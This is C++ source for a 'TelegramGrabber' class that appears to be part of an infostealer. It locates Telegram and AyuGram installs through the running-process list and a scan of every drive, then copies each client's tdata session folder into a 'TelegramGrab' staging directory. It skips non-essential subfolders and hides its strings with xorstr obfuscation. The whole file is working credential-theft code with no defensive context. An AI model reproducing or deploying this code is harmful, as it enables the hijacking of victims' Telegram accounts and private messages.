#include "messenger/telegram_grabber.h"
#include <windows.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <fstream>
#include <vector>
#include <filesystem>
#include <thread>
#include <future>
#include <atomic>
#include "utils/utils.h"
#include "xorstr.h"

namespace fs = std::filesystem;

TelegramGrabber::TelegramGrabber() : telegramPath(xorstr("")), ayugramPath(xorstr("")) {}

bool TelegramGrabber::findTelegramProcesses() {
    telegramPath = xorstr("");
    ayugramPath = xorstr("");

    bool telegramFound = false;
    bool ayugramFound = false;

    std::string telegramTempPath = getProcessPathByName(xorstr("telegram.exe"));
    if (!telegramTempPath.empty()) {
        telegramPath = telegramTempPath;
        telegramFound = true;
    }

    std::string ayugramTempPath = getProcessPathByName(xorstr("ayugram.exe"));
    if (!ayugramTempPath.empty()) {
        ayugramPath = ayugramTempPath;
        ayugramFound = true;
    }

    if (telegramFound && !ayugramFound) {
        std::string ayugramDir = xorstr("");
        bool found = findTelegramOnAllDrives(xorstr("ayugram.exe"), ayugramDir);
        if (found) {
            ayugramPath = ayugramDir;
        }
    }
    else if (ayugramFound && !telegramFound) {
        std::string telegramDir = xorstr("");
        bool found = findTelegramOnAllDrives(xorstr("telegram.exe"), telegramDir);
        if (found) {
            telegramPath = telegramDir;
        }
    }

    return telegramFound || ayugramFound;
}bool TelegramGrabber::findTelegramProcess(const wchar_t* name) {
    HANDLE hProcessSnap;
    PROCESSENTRY32 pe32;
    hProcessSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hProcessSnap == INVALID_HANDLE_VALUE) {
        return false;
    }

    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (!Process32First(hProcessSnap, &pe32)) {
        CloseHandle(hProcessSnap);
        return false;
    }

    std::wstring target_name = name;
    std::transform(target_name.begin(), target_name.end(), target_name.begin(), towlower);

    do {
        std::wstring exeFile(pe32.szExeFile);
        std::transform(exeFile.begin(), exeFile.end(), exeFile.begin(), towlower);

        if (exeFile == target_name) {
            CloseHandle(hProcessSnap);
            return true;
        }
    } while (Process32Next(hProcessSnap, &pe32));

    CloseHandle(hProcessSnap);
    return false;
}


bool TelegramGrabber::findTelegramOnAllDrives() {
    bool telegramFound = findTelegramOnAllDrives(xorstr("telegram.exe"), telegramPath);
    bool ayugramFound = findTelegramOnAllDrives(xorstr("ayugram.exe"), ayugramPath);
    return telegramFound || ayugramFound;
}

bool TelegramGrabber::findTelegramOnAllDrives(const char* clientName, std::string& clientPath) {
    DWORD drives = GetLogicalDrives();
    std::string foundPath;

    for (char drive = 'A'; drive <= 'Z'; ++drive) {
        if (drives & (1 << (drive - 'A'))) {
            std::string rootPath = std::string(1, drive) + xorstr(":\\");

            if (searchTelegramInDirectory(rootPath, clientName, foundPath)) {
                clientPath = foundPath;
                return true;
            }
        }
    }

    clientPath = xorstr("");
    return false;
}

bool TelegramGrabber::searchTelegramInDirectory(const fs::path& directory, const char* clientName, std::string& clientPath) {
    try {
        std::vector<std::string> excludeFolders = {
            xorstr("Windows"),
            xorstr("Microsoft"),
            xorstr("Êîðçèíà"),
            xorstr("$RECYCLE.BIN"),
            xorstr("$Recycle.Bin"),
            xorstr("Recycle Bin"),
            xorstr("System Volume Information"),
            xorstr("ProgramData"),
            xorstr("vcpkg-master"),
            xorstr("Windows.old")
        };

        std::wstring wClientName = string_to_wstring(clientName);
        std::string foundPath;

        std::vector<fs::path> subdirectories;
        try {
            for (const auto& entry : fs::directory_iterator(directory, fs::directory_options::skip_permission_denied)) {
                if (entry.is_directory()) {
                    subdirectories.push_back(entry.path());
                }
            }
        }
        catch (const fs::filesystem_error& e) {
            return false;
        }
        catch (const std::exception& e) {
            return false;
        }

        for (const auto& subdir : subdirectories) {
            std::string folderName = subdir.filename().string();

            if (std::find(excludeFolders.begin(), excludeFolders.end(), folderName) != excludeFolders.end()) {
                continue;
            }

            try {
                for (const auto& entry : fs::recursive_directory_iterator(subdir, fs::directory_options::skip_permission_denied)) {
                    if (entry.is_regular_file()) {
                        std::wstring fileName = entry.path().filename().wstring();
                        std::transform(fileName.begin(), fileName.end(), fileName.begin(), towlower);

                        if (fileName == wClientName) {
                            fs::path parentPath = entry.path().parent_path();

                            bool isExcluded = false;
                            for (const auto& excludeFolder : excludeFolders) {
                                if (parentPath.string().find(excludeFolder) != std::string::npos) {
                                    isExcluded = true;
                                    break;
                                }
                            }

                            if (!isExcluded) {
                                foundPath = parentPath.string();
                                clientPath = foundPath;
                                return true;
                            }
                        }
                    }
                }
            }
            catch (const fs::filesystem_error& e) {
            }
            catch (const std::exception& e) {
            }
        }
    }
    catch (const std::exception& e) {
    }

    return false;
}


std::string TelegramGrabber::getTelegramPath() const {
    return telegramPath;
}
std::string TelegramGrabber::getAyuGramPath() const {
    return ayugramPath;
}

std::string TelegramGrabber::getProcessPath(DWORD processID) {
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, processID);
    if (hProcess == nullptr) {
        return "";
    }

    WCHAR path[MAX_PATH];
    if (GetModuleFileNameExW(hProcess, nullptr, path, MAX_PATH) == 0) {
        CloseHandle(hProcess);
        return "";
    }

    CloseHandle(hProcess);

    int size_needed = WideCharToMultiByte(CP_UTF8, 0, path, -1, nullptr, 0, nullptr, nullptr);
    std::string result(size_needed, 0);
    WideCharToMultiByte(CP_UTF8, 0, path, -1, &result[0], size_needed, nullptr, nullptr);
    result.pop_back();

    return fs::path(result).parent_path().string();
}

std::string TelegramGrabber::getProcessPathByName(const char* processName) {
    HANDLE hProcessSnap;
    PROCESSENTRY32 pe32;
    hProcessSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (hProcessSnap == INVALID_HANDLE_VALUE) {
        return "";
    }

    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (!Process32First(hProcessSnap, &pe32)) {
        CloseHandle(hProcessSnap);
        return "";
    }

    std::wstring target_name = string_to_wstring(processName);
    std::transform(target_name.begin(), target_name.end(), target_name.begin(), towlower);

    do {
        std::wstring exeFile(pe32.szExeFile);
        std::transform(exeFile.begin(), exeFile.end(), exeFile.begin(), towlower);

        if (exeFile == target_name) {
            std::string processPath = getProcessPath(pe32.th32ProcessID);
            CloseHandle(hProcessSnap);
            return processPath;
        }
    } while (Process32Next(hProcessSnap, &pe32));

    CloseHandle(hProcessSnap);
    return "";
}

bool TelegramGrabber::shouldCopyFolder(const std::string& folderName) {
    std::vector<std::string> excludeFolders = {
        xorstr("working"),
        xorstr("user_data"),
        xorstr("user_data#2"),
        xorstr("user_data#3"),
        xorstr("user_data#4"),
        xorstr("dumps"),
        xorstr("emoji"),
        xorstr("tdummy"),
        xorstr("temp"),
        xorstr("countries"),
        xorstr("experimental_options"),
        xorstr("prefix"),
        xorstr("shortcuts-custom"),
        xorstr("shortcuts-default"),
        xorstr("webview")
    };

    for (const auto& excludeFolder : excludeFolders) {
        if (folderName.find(excludeFolder) != std::string::npos) {
            return false;
        }
    }
    return true;
}

bool TelegramGrabber::copyTdata(const std::string& destination) {
    // Сначала проверяем, есть ли что копировать
    bool telegramExists = false;
    bool ayugramExists = false;

    fs::path telegramTdata;
    fs::path ayugramTdata;

    if (!telegramPath.empty()) {
        telegramTdata = fs::path(telegramPath) / xorstr("tdata");
        if (fs::exists(telegramTdata)) telegramExists = true;
    }

    if (!ayugramPath.empty()) {
        ayugramTdata = fs::path(ayugramPath) / xorstr("tdata");
        if (fs::exists(ayugramTdata)) ayugramExists = true;
    }

    if (!telegramExists && !ayugramExists) {
        return false;
    }

    fs::path telegramGrabPath = fs::path(destination) / xorstr("TelegramGrab");
    if (!fs::exists(telegramGrabPath)) {
        if (!fs::create_directory(telegramGrabPath)) {
            return false;
        }
    }

    if (telegramExists) {
        copyTdataInternal(telegramPath, telegramGrabPath / xorstr("Telegram"));
    }

    if (ayugramExists) {
        copyTdataInternal(ayugramPath, telegramGrabPath / xorstr("AyuGram"));
    }

    return true;
}

bool TelegramGrabber::copyTdataInternal(const std::string& clientPath, const fs::path& destinationPath) {
    fs::path tdataPath = fs::path(clientPath) / xorstr("tdata");

    if (!fs::exists(destinationPath)) {
        if (!fs::create_directory(destinationPath)) {
            return false;
        }
    }

    try {
        for (const auto& entry : fs::directory_iterator(tdataPath)) {
            std::string folderName = entry.path().filename().string();
            if (shouldCopyFolder(folderName)) {
                fs::copy(entry.path(), destinationPath / folderName, fs::copy_options::recursive | fs::copy_options::overwrite_existing);
            }
        }
    }
    catch (const std::exception& e) {
        return false;
    }

    return true;
}